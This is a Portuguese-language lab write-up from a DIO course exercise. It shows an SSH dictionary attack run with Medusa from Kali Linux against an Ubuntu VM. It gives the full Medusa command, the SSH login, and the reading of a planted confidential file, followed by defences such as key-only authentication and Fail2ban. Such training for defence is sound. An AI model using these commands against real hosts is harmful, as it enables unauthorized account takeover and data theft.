#  Teste de Ataque de Dicionário via SSH com Medusa em Ambiente Ubuntu
Atividade prática desenvolvida pela plataforma da [DIO](https://dio.me) com o objetivo de simular um ataque de intrusão de forma ética em um ambiente controlado, para verificar os possíveis riscos quando se utilizam credenciais fracas no serviço de acesso remoto (SSH).
---
##  Explicação Rápida de Brute-Force
- **Força Bruta:** Testar todas as combinações matemáticas possíveis utilizando letras, números e caracteres especiais. É muito demorado para senhas longas.
- **Ataque de Dicionário:** Utilizar uma lista prévia de nomes de usuários e senhas comuns. É muito mais rápido porque as pessoas costumam usar padrões e senhas previsíveis.
---
##  Cenário e Escopo
- **Alvo:** Máquina Virtual / host com Ubuntu Desktop (IP: `192.168.56.104`)
- **Atacante:** Kali Linux
- **Serviço Auditado:** SSH (Porta padrão 22)
- **Conta Alvo:** Usuário de departamento (`isa_financeiro`)
- **Objetivo:** Demonstrar como se pode invadir um sistema e obter informações confidenciais a partir de uma falha de credencial utilizando o Medusa.
---
##  Ferramentas Utilizadas
- **Sistema Operacional do Alvo:** Ubuntu
- **Sistema Operacional Atacante:** Kali Linux
- **Ferramenta de Ataque:** Medusa
- **Serviço Utilizado:** Servidor OpenSSH (`sshd`)
- **Wordlist:** Dicionário de senhas (`senhas.txt`) e usuários (`users.txt`)
---
##  Passo a Passo da Execução
### 1. Preparação do Ambiente no Ubuntu
Configurando o usuário e criando o arquivo confidencial simulado:
```bash
# Criação do usuário do departamento financeiro
sudo adduser isa_financeiro
# Criação do diretório e arquivo confidencial
sudo su - isa_financeiro
mkdir relatorios
cd relatorios
cat << 'EOF' > lucro_anual.txt
========================================
RELATÓRIO CONFIDENCIAL - DIRETORIA
Lucro Líquido Q3/Q4: R$ 1.450.000,00
Status: Aprovado
========================================
EOF
exit
```
---
### 2. Execução do Teste com Medusa
Criando a Wordlist para o teste

![Criação do dDicionário](Wordlist.jpeg)

No Kali Linux, após a criação das listas de usuários e senhas, o Medusa foi configurado para testar as combinações contra o serviço remoto SSH do Ubuntu:
```bash
medusa -h 192.168.56.104 -U users.txt -P senhas.txt -M ssh -t 4
```
> **Parâmetros Utilizados:**
> - `-h`: IP da máquina alvo (`192.168.56.104`).
> - `-U`: Lista com os nomes de usuários a testar (`users.txt`).
> - `-P`: Lista com as senhas a testar (`senhas.txt`).
> - `-M ssh`: Módulo do protocolo SSH.
> - `-t 4`: Número de threads simultâneas para acelerar o teste.

![Execução do Medusa](Account_Found.jpeg)
---
### 3. Pós-Exploração (Acesso Remoto via SSH)
Após obter a credencial válida com o Medusa, realizamos o login legítimo para navegar pelo ambiente do usuário e encontrar as informações confidenciais:
```bash
# Logando com a credencial encontrada
ssh isa_financeiro@192.168.56.104
# Navegação e visualização de dados confidenciais
cd relatorios
cat lucro_anual.txt
```
![Buscando por arquivos confidenciais](Pos_exploracao.jpeg)
---
##  Análise de Risco
1. **Comprometimento de Conta Crítica:** O setor financeiro lida com dados sensíveis e conformidade com a **LGPD**. O vazamento desses dados pode comprometer tanto a empresa quanto seus clientes, tendo informações expostas, vendidas ou utilizadas para espionagem industrial e extorsão.
2. **Ausência de Restrições:** Serviços SSH sem controle de tentativas permitem que um invasor realize múltiplos testes de invasão por ataque de força bruta/dicionário sem ser bloqueado.
---
##  Medidas de Defesa
1. **Desativar Login por Senha:**
   Configurar autenticação exclusiva via chaves públicas no `/etc/ssh/sshd_config`:
   ```text
   PasswordAuthentication no
   PubkeyAuthentication yes
   ```
2. **Implementar Bloqueio com Fail2ban:**
   Instalar e configurar o Fail2ban para monitorar o log do SSH (`/var/log/auth.log`) e banir IPs temporariamente após 3 a 5 falhas consecutivas.
3. **Alterar a Porta Padrão (22):**
   Reduz o ruído de scanners automáticos da internet (embora não substitua uma autenticação forte).
---
##  Reflexão Ética
> "O mundo da cibersegurança é mais vulnerável do que parece, pois não existem sistemas 100% seguros: alguma brecha sempre existe! Como hacker ético, tenho que desenvolver métodos e práticas para preservar as informações, mantendo a confidencialidade, integridade e disponibilidade (CID) sem causar danos a empresas ou clientes. Tendo ciência das tecnologias de intrusão, devo usá-las somente para o bem, sem prejudicar o próximo e sem expor suas informações ou segredos. Afinal, nem toda informação tem que estar em minhas mãos!"
---
##  Autor
- **Gabriel Camargo**
- GitHub: [@GabrielCamargocoder](https://github.com/GabrielCamargocoder)







